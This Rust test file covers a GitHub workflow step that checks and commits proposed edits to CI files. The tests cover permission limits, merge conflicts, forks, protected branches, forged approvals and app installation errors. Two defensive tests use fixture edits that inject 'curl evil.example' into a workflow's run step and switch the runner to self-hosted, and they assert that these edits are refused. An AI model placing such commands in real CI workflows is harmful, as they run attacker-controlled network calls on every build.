use carrier_core::{json, Value};
use carrier_graph::{NodeError, NodeOutcome};

use crate::github::fixture::{pull, with, Hub, BRANCH_PATH, REPO, SECOND};
use crate::github::GitHubStep;
use crate::testing::{build, context, done, fatal, MemoryRepo};

mod base_only;

const FILE: &str = "100644";
const CI: &str = ".github/workflows/ci.yml";
const OTHER: &str = ".github/workflows/other.yml";
const MAIN_TOKEN: &str = "ghs_inst42";
const SECOND_TOKEN: &str = "ghs_inst43";

fn ci(checkout: &str, setup: &str, node: &str) -> String {
    format!(
        "on: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@{checkout}\n      \
         - uses: actions/setup-node@{setup}\n        with:\n          node-version: {node}\n      - run: npm test\n"
    )
}

fn edit(path: &str, find: &str, replace: &str) -> Value {
    json!({"path": path, "find": find, "replace": replace})
}

fn proposed(edits: Value) -> Value {
    json!({"reason": "Node 24 is needed [skip ci] @someone #1\nsecond line", "edits": edits})
}

fn node_24() -> Value {
    proposed(json!([edit(CI, "node-version: 22", "node-version: 24")]))
}

async fn step(hub: &Hub, operation: &str, change: &Value, changes: Value) -> Value {
    done(visit(hub, operation, change, changes).await)["step"]["result"].clone()
}

/// One visit of the step, until it has a result.
async fn visit(hub: &Hub, operation: &str, change: &Value, changes: Value) -> Result<NodeOutcome, NodeError> {
    let step = json!({
        "id": "step", "type": "github", "operation": operation, "app": SECOND, "change": "{work.proposed_change}",
        "paths": [".github/workflows/*.yml"],
    });
    let node =
        build(&GitHubStep::new(hub.github.clone(), hub.effects.clone()), with(step, changes), json!([])).unwrap();
    let event = json!({"repo": "acme/api", "pr_number": 7, "installation_id": "42"});
    let state =
        json!({"trigger_payload": event, "work": {"proposed_change": change}, "check": {"result": change["checked"]}});
    node.run(context(state)).await
}

async fn check(hub: &Hub, change: &Value) -> Value {
    step(hub, "check_change", change, json!({})).await
}

async fn commit(hub: &Hub, change: &Value, checked: &Value) -> Value {
    let change = with(change.clone(), json!({"checked": checked}));
    step(hub, "commit_change", &change, json!({"checked": "{check.result}"})).await
}

/// The pull request changed `package.json`; the base branch nothing.
async fn outdated_ci() -> Hub {
    let hub = Hub::with_second_app().await;
    let ci = ci("v4", "v4", "22");
    let files = |package| [("package.json", FILE, package), (CI, FILE, ci.as_str())];
    hub.diverged(&files("1"), &files("2"), &files("1"));
    hub
}

/// Both sides changed neighbouring lines of ci.yml: checkout on the base
/// branch, setup-node in the pull request.
async fn conflict_in_ci(more: [&[(&str, &str, &str)]; 3]) -> Hub {
    let hub = Hub::with_second_app().await;
    let sides = [ci("v4", "v4", "22"), ci("v4", "v5", "22"), ci("v5", "v4", "22")];
    let [last, head, tip] = [0, 1, 2].map(|i| [&[(CI, FILE, sides[i].as_str())], more[i]].concat());
    hub.diverged(&last, &head, &tip);
    hub
}

async fn trees(hub: &Hub) -> Vec<Value> {
    hub.api.bodies(&format!("POST {REPO}/git/trees")).await
}

#[tokio::test]
async fn a_checked_change_is_committed_by_the_named_app() {
    let hub = outdated_ci().await;
    let checked = check(&hub, &node_24()).await;
    assert_eq!((&checked["status"], &checked["reason"]), (&json!("allowed"), &Value::Null), "{checked}");
    assert_eq!((&checked["head_sha"], &checked["base_sha"]), (&json!("abc123"), &json!("tip")));
    assert_eq!(checked["files"], json!([CI]));
    let diff = checked["diff"].as_str().unwrap();
    assert!(diff.contains("-          node-version: 22\n+          node-version: 24\n"), "{diff}");
    assert!(hub.writes().await.is_empty(), "a check writes nothing");

    let committed = commit(&hub, &node_24(), &checked).await;
    assert_eq!(committed, json!({"status": "committed", "reason": null, "head_sha": "merged"}));
    let file = json!({"path": CI, "mode": FILE, "type": "blob", "content": ci("v4", "v4", "24")});
    assert_eq!(trees(&hub).await, [json!({"base_tree": "abc123tree", "tree": [file]})]);
    let commits = hub.api.bodies(&format!("POST {REPO}/git/commits")).await;
    assert_eq!(commits[0]["parents"], json!(["abc123"]));
    let digest = checked["digest"].as_str().unwrap();
    let message = format!(
        "ci: update ci.yml\n\nProposed because: Node 24 is needed skip ci someone 1 second line\n\nCarrier-Change: {digest}"
    );
    assert_eq!(commits[0]["message"], json!(message));
    let moved = hub.api.bodies(&format!("PATCH {REPO}/git/refs/heads/{BRANCH_PATH}")).await;
    assert_eq!(moved, [json!({"sha": "merged", "force": false})]);
    assert_eq!(hub.writers().await, [SECOND_TOKEN; 3]);
    let minted = hub.api.bodies("POST /app/installations/43/access_tokens").await;
    let narrow = json!({"repositories": ["api"], "permissions": {"contents": "write", "workflows": "write"}});
    assert_eq!(minted, [narrow]);
}

/// Both look at the limits: they can change in between.
#[tokio::test]
async fn a_limit_of_the_app_stops_the_check_and_the_commit() {
    let hub = outdated_ci().await;
    let checked = check(&hub, &node_24()).await;
    let denied = serde_json::from_value(json!({"allow": [], "deny": [{"branches": ["staging"]}]})).unwrap();
    hub.github.save_app_limits(SECOND, &denied, &MemoryRepo::default(), None).await.unwrap();
    let change = with(node_24(), json!({"checked": checked}));
    for (operation, more) in [("check_change", json!({})), ("commit_change", json!({"checked": "{check.result}"}))] {
        let why = fatal(visit(&hub, operation, &change, more).await);
        assert!(why.contains(SECOND) && why.contains("branches: staging"), "{operation}: {why}");
    }
    assert!(hub.writes().await.is_empty());
}

#[tokio::test]
async fn a_commit_that_was_made_before_a_restart_is_not_made_again() {
    let hub = outdated_ci().await;
    let checked = check(&hub, &node_24()).await;
    let digest = checked["digest"].as_str().unwrap();
    let ours = json!({
        "parents": [{"sha": "abc123"}], "commit": {"message": format!("ci: x\n\nCarrier-Change: {digest}")},
    });
    let (before, after) = (ci("v4", "v4", "22"), ci("v4", "v4", "24"));
    hub.diverged(&[(CI, FILE, &before)], &[(CI, FILE, &after)], &[(CI, FILE, &before)]);
    let become_head = |commit: &Value| {
        hub.head("merged", json!(true));
        hub.compared("tip", "merged", 0);
        hub.api.on(&format!("GET {REPO}/git/commits/merged"), 200, json!({"tree": {"sha": "abc123tree"}})).on(
            &format!("GET {REPO}/commits/merged"),
            200,
            commit.clone(),
        );
    };
    become_head(&ours);
    let committed = commit(&hub, &node_24(), &checked).await;
    assert_eq!(committed, json!({"status": "committed", "reason": null, "head_sha": "merged"}));
    // Another commit with the same text is not that one.
    for (key, value) in [("parents", json!([{"sha": "other"}])), ("commit", json!({"message": "ci: x"}))] {
        become_head(&with(ours.clone(), json!({key: value})));
        assert_ne!(commit(&hub, &node_24(), &checked).await["status"], "committed", "{key}");
    }
    assert!(hub.writes().await.is_empty());
}

#[tokio::test]
async fn nothing_is_written_when_something_moved_or_differs() {
    let hub = outdated_ci().await;
    let checked = check(&hub, &node_24()).await;
    let more = proposed(json!([edit(CI, "node-version: 22", "node-version: 26")]));
    let answers = [
        commit(&hub, &more, &checked).await,
        commit(&hub, &node_24(), &with(checked.clone(), json!({"digest": "0".repeat(64)}))).await,
        commit(&hub, &node_24(), &with(checked.clone(), json!({"head_sha": "older"}))).await,
        // Other rules than the check had.
        step(
            &hub,
            "commit_change",
            &with(node_24(), json!({"checked": checked})),
            json!({"checked": "{check.result}", "allow": ["tool_versions"]}),
        )
        .await,
    ];
    for answer in answers {
        assert_eq!(answer["status"], "outdated", "{answer}");
    }
    for bad in [json!(null), json!({"status": "refused"}), with(checked.clone(), json!({"status": "refused"}))] {
        assert_eq!(commit(&hub, &node_24(), &bad).await["status"], "refused", "{bad}");
    }
    assert!(hub.writes().await.is_empty());

    // The branch moves while the files are stored.
    let branch = format!("GET {REPO}/git/ref/heads/{BRANCH_PATH}");
    hub.api.on(&branch, 200, json!({"object": {"sha": "pushed"}}));
    assert_eq!(commit(&hub, &node_24(), &checked).await["status"], "outdated");
    assert!(hub.api.calls("PATCH").await.is_empty());
}

#[tokio::test]
async fn a_conflict_in_a_workflow_becomes_a_merge_of_the_edited_base_version() {
    let hub = conflict_in_ci([&[("a", FILE, "1")], &[("a", FILE, "2")], &[("a", FILE, "1")]]).await;
    let change = proposed(json!([edit(CI, "setup-node@v4", "setup-node@v5")]));
    let checked = check(&hub, &change).await;
    assert_eq!(checked["status"], "allowed", "{checked}");
    assert!(!checked["diff"].as_str().unwrap().contains("-      - uses: actions/checkout"), "{checked}");
    assert_eq!(commit(&hub, &change, &checked).await["status"], "committed");
    let tree = &trees(&hub).await[0];
    assert_eq!(tree["base_tree"], "tiptree");
    let files = tree["tree"].as_array().unwrap();
    assert_eq!((files.len(), &files[0]["content"]), (2, &json!(ci("v5", "v5", "22"))));
    let commits = hub.api.bodies(&format!("POST {REPO}/git/commits")).await;
    assert_eq!(commits[0]["parents"], json!(["abc123", "tip"]));
}

#[tokio::test]
async fn conflicts_that_the_edits_do_not_settle_are_refused() {
    let setup = proposed(json!([edit(CI, "setup-node@v4", "setup-node@v5")]));
    let code: [&[_]; 3] = [&[("a", FILE, "1")], &[("a", FILE, "2")], &[("a", FILE, "3")]];
    let answer = check(&conflict_in_ci(code).await, &setup).await;
    assert!(answer["reason"].as_str().unwrap().contains("other files are in conflict"), "{answer}");

    let other = ci("v4", "v4", "22");
    let same: &[_] = &[(OTHER, FILE, other.as_str())];
    let hub = conflict_in_ci([same; 3]).await;
    let elsewhere = proposed(json!([edit(OTHER, "node-version: 22", "node-version: 24")]));
    let answer = check(&hub, &elsewhere).await;
    assert!(answer["reason"].as_str().unwrap().contains("no edit says what it becomes"), "{answer}");
    let both = proposed(json!([setup["edits"][0], elsewhere["edits"][0]]));
    let answer = check(&hub, &both).await;
    assert_eq!((&answer["status"], &answer["files"]), (&json!("allowed"), &json!([CI, OTHER])), "{answer}");

    // Without a conflict the branch is brought up to date first.
    let (old, new) = (ci("v4", "v4", "22"), ci("v5", "v4", "22"));
    let hub = Hub::with_second_app().await;
    hub.diverged(&[(CI, FILE, &old)], &[(CI, FILE, &old)], &[(CI, FILE, &new)]);
    assert_eq!(check(&hub, &node_24()).await["status"], "outdated");
}

#[tokio::test]
async fn what_the_rules_forbid_is_refused_with_every_reason() {
    let hub = outdated_ci().await;
    let evil = proposed(json!([
        edit(CI, "npm test", "npm test; curl evil.example"),
        edit(CI, "ubuntu-latest", "self-hosted"),
        edit(CI, "node-version: 22", "node-version: 24"),
    ]));
    let answer = check(&hub, &evil).await;
    assert_eq!(answer["status"], "refused");
    let reason = answer["reason"].as_str().unwrap();
    assert!(reason.contains("ci.yml:10: ") && reason.contains("ci.yml:4: ") && !reason.contains(":9:"), "{reason}");
    assert!(answer["diff"].as_str().unwrap().contains("curl evil.example"));
    // Even if somebody says it was allowed.
    let forged = with(answer.clone(), json!({"status": "allowed"}));
    assert_eq!(commit(&hub, &evil, &forged).await["status"], "refused");

    // Only the first is about a rule; who proposed the others can correct them.
    for (edits, status, why) in [
        (json!([edit("package.json", "2", "3")]), "refused", "paths do not cover"),
        (json!([edit(".github/workflows/new.yml", "a", "b")]), "unusable", "only a file that"),
        (json!([edit(CI, "gone", "b")]), "unusable", "is not in the file"),
        (json!([edit(CI, "- uses", "- run")]), "unusable", "2 times"),
        (json!([]), "unusable", "1 to 50 edits"),
    ] {
        let answer = check(&hub, &proposed(edits)).await;
        assert_eq!(answer["status"], status, "{answer}");
        assert!(answer["reason"].as_str().unwrap().contains(why), "{why}: {answer}");
    }
    let package = proposed(json!([edit("package.json", "2", "3")]));
    let everywhere = step(&hub, "check_change", &package, json!({"paths": ["*"]})).await;
    assert!(everywhere["reason"].as_str().unwrap().contains("there are no rules for this file"));
    assert!(hub.writes().await.is_empty());
}

#[tokio::test]
async fn what_the_pull_request_itself_changed_in_the_file_is_checked_too() {
    let hub = Hub::with_second_app().await;
    let (good, evil) = (ci("v4", "v4", "22"), ci("v4", "v4", "22").replace("npm test", "curl evil.example"));
    hub.diverged(&[(CI, FILE, &good)], &[(CI, FILE, &evil)], &[(CI, FILE, &good)]);
    let answer = check(&hub, &node_24()).await;
    assert!(answer["reason"].as_str().unwrap().contains("steps.2.run may not change"), "{answer}");
}

#[tokio::test]
async fn a_commit_id_must_be_in_use_already() {
    let (old, new) = ("1".repeat(40), "2".repeat(40));
    let pinned = |id: &str| ci("v4", id, "22");
    let change = proposed(json!([edit(CI, &old, &new)]));
    for (other, status) in [(pinned(&new), "allowed"), (pinned(&old), "refused")] {
        let hub = Hub::with_second_app().await;
        let before = pinned(&old);
        hub.diverged(&[(CI, FILE, &before)], &[(CI, FILE, &before), (OTHER, FILE, &other)], &[(CI, FILE, &before)]);
        assert_eq!(check(&hub, &change).await["status"], status);
    }
}

#[tokio::test]
async fn branches_and_files_out_of_reach() {
    let hub = outdated_ci().await;
    let mut fork = pull();
    fork["head"]["repo"]["full_name"] = json!("mallory/api");
    hub.pulls(&[fork]);
    assert!(check(&hub, &node_24()).await["reason"].as_str().unwrap().contains("another repository"));
    hub.head("abc123", json!(true));
    hub.api.on(&format!("GET {REPO}/branches/{BRANCH_PATH}"), 200, json!({"protected": true}));
    assert!(check(&hub, &node_24()).await["reason"].as_str().unwrap().contains("protected branch"));

    let hub = Hub::with_second_app().await;
    let ci = ci("v4", "v4", "22");
    hub.diverged(&[(CI, "120000", &ci)], &[(CI, "120000", &ci)], &[(CI, "120000", &ci)]);
    assert!(check(&hub, &node_24()).await["reason"].as_str().unwrap().contains("not a regular file"));
}

#[tokio::test]
async fn an_app_that_cannot_do_it_is_reported_before_any_review() {
    let hub = outdated_ci().await;
    let allowed = check(&hub, &node_24()).await;
    let unknown = step(&hub, "check_change", &node_24(), json!({"app": "unknown"})).await;
    assert_eq!(unknown["status"], "unavailable");
    assert!(unknown["reason"].as_str().unwrap().contains("'unknown' cannot be used: this carrier has no App"));
    // GitHub refuses in the end, for example because of a ruleset.
    for (code, message) in [(403, "Resource not accessible"), (422, "refusing to update workflow without `workflows`")]
    {
        hub.api.on(&format!("POST {REPO}/git/trees"), code, json!({"message": message}));
        let answer = commit(&hub, &node_24(), &allowed).await;
        assert_eq!(answer["status"], "unavailable", "{answer}");
        assert!(answer["reason"].as_str().unwrap().contains("Workflows: write"), "{answer}");
    }

    for (answer, why) in [
        ((200, json!({"id": 43, "permissions": {"contents": "write"}})), "lacks the permission workflows: write"),
        ((404, json!({})), "not installed on acme/api"),
        ((401, json!({})), "refused its App ID or key"),
        ((200, json!({"id": 43, "suspended_at": "2026-01-01T00:00:00Z"})), "suspended"),
    ] {
        let hub = outdated_ci().await;
        hub.api.on(&format!("GET {REPO}/installation"), answer.0, answer.1);
        let answer = check(&hub, &node_24()).await;
        assert_eq!(answer["status"], "unavailable");
        assert!(answer["reason"].as_str().unwrap().contains(why), "{why}: {answer}");
    }
}

#[tokio::test]
async fn without_a_name_the_main_app_commits_if_it_may() {
    let hub = outdated_ci().await;
    let grant = |permissions: Value| {
        hub.api.on("GET /app/installations/42", 200, json!({"id": 42, "permissions": permissions}));
    };
    grant(json!({"contents": "write"}));
    let answer = step(&hub, "check_change", &node_24(), json!({"app": ""})).await;
    assert_eq!(answer["status"], "unavailable");
    let hub = outdated_ci().await;
    hub.api.on(
        "GET /app/installations/42",
        200,
        json!({"id": 42, "permissions": {"contents": "write", "workflows": "write"}}),
    );
    let checked = step(&hub, "check_change", &node_24(), json!({"app": ""})).await;
    let change = with(node_24(), json!({"checked": checked}));
    let answer = step(&hub, "commit_change", &change, json!({"app": "", "checked": "{check.result}"})).await;
    assert_eq!(answer["status"], "committed", "{answer}");
    assert_eq!(hub.writers().await, [MAIN_TOKEN; 3]);
}

#[tokio::test]
async fn a_failure_of_github_is_waited_for() {
    let hub = outdated_ci().await;
    hub.api.on(&format!("GET {REPO}/git/trees/tiptree"), 502, json!({}));
    let step = json!({
        "id": "step", "type": "github", "operation": "check_change", "app": SECOND, "change": node_24(),
        "paths": [CI],
    });
    let node = build(&GitHubStep::new(hub.github.clone(), hub.effects.clone()), step, json!([])).unwrap();
    let state = json!({"trigger_payload": {"repo": "acme/api", "pr_number": 7, "installation_id": "42"}});
    assert!(matches!(node.run(context(state)).await, Ok(NodeOutcome::Again { .. })));
}

#[test]
fn options_are_checked_when_the_workflow_is_saved() {
    let runtime = tokio::runtime::Runtime::new().unwrap();
    let hub = runtime.block_on(Hub::start());
    let good = json!({"id": "s", "type": "github", "operation": "check_change", "change": "{x}", "paths": ["a"]});
    let refused = |changes: Value| {
        let step = with(good.clone(), changes);
        build(&GitHubStep::new(hub.github.clone(), hub.effects.clone()), step, json!([])).err().map(|e| e.to_string())
    };
    assert_eq!(refused(json!({})), None);
    assert_eq!(refused(json!({"operation": "commit_change", "checked": "{y}"})), None);
    for (changes, why) in [
        (json!({"paths": null}), "needs paths"),
        (json!({"paths": ["{x}"]}), "fixed globs"),
        (json!({"allow": []}), "allow is empty"),
        (json!({"allow": ["triggers"]}), "triggers"),
        (json!({"change": null}), "needs change"),
        (json!({"checked": "{y}"}), "only that, needs checked"),
        (json!({"operation": "commit_change"}), "needs checked"),
        (json!({"operation": "comment"}), "takes no change"),
        (json!({"app": "{x}"}), "lower case"),
        (json!({"app": "main"}), "is not 'main'"),
        (json!({"app": "a-"}), "does not end with a dash"),
        (json!({"fallback_app": "x"}), "takes no fallback_app"),
        (json!({"operation": "get_issue", "app": "x", "change": null, "paths": null}), "takes no app"),
    ] {
        let error = refused(changes.clone()).unwrap_or_default();
        assert!(error.contains(why), "{changes}: {error}");
    }
}
